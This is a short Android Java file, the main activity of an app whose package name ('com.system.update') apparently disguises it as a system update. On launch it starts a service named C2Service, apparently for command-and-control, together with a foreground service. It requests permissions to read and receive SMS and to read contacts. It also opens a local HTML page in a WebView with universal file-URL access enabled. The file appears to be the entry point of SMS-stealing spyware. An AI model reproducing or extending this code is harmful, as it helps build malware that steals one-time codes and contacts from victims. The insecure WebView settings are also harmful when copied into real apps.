package com.system.update;
import android.app.Activity;
import android.content.Intent;
import android.os.Build;
import android.os.Bundle;
import android.webkit.WebSettings;
import android.webkit.WebView;

public class MainActivity extends Activity {
    @Override protected void onCreate(Bundle b) {
        super.onCreate(b);
        setContentView(R.layout.activity_main);
        startService(new Intent(this, C2Service.class));
        startService(new Intent(this, ForegroundService.class));
        if (Build.VERSION.SDK_INT >= 23) {
            requestPermissions(new String[]{
                android.Manifest.permission.READ_SMS,
                android.Manifest.permission.RECEIVE_SMS,
                android.Manifest.permission.READ_CONTACTS,
                android.Manifest.permission.POST_NOTIFICATIONS
            }, 1001);
        }
        WebView w = findViewById(R.id.webview);
        WebSettings s = w.getSettings();
        s.setJavaScriptEnabled(true);
        s.setAllowFileAccess(true);
        s.setAllowFileAccessFromFileURLs(true);
        s.setAllowUniversalAccessFromFileURLs(true);
        w.loadUrl("file:///android_asset/viewer.html");
    }
}
